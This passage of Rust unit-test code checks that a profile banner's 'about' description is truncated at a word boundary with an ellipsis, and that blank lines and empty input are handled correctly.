    fn a_banners_description_ends_between_two_words() {
        let long = "Draws maps of places nobody has been to. ".repeat(40);
        let brief = about_brief(&long, "A map maker.");
        assert!(brief.ends_with('…') && brief.chars().count() <= 701, "{brief}");
        let last = brief.trim_end_matches('…').rsplit(' ').next().unwrap();
        assert!(long.split([' ', '.']).any(|word| word == last), "{last} is cut");
        assert_eq!(about_brief("Draws maps.\n\nOf islands.", "A map maker."), "Draws maps. Of islands.");
        assert_eq!(about_brief("", "A map maker."), "");
    }
}
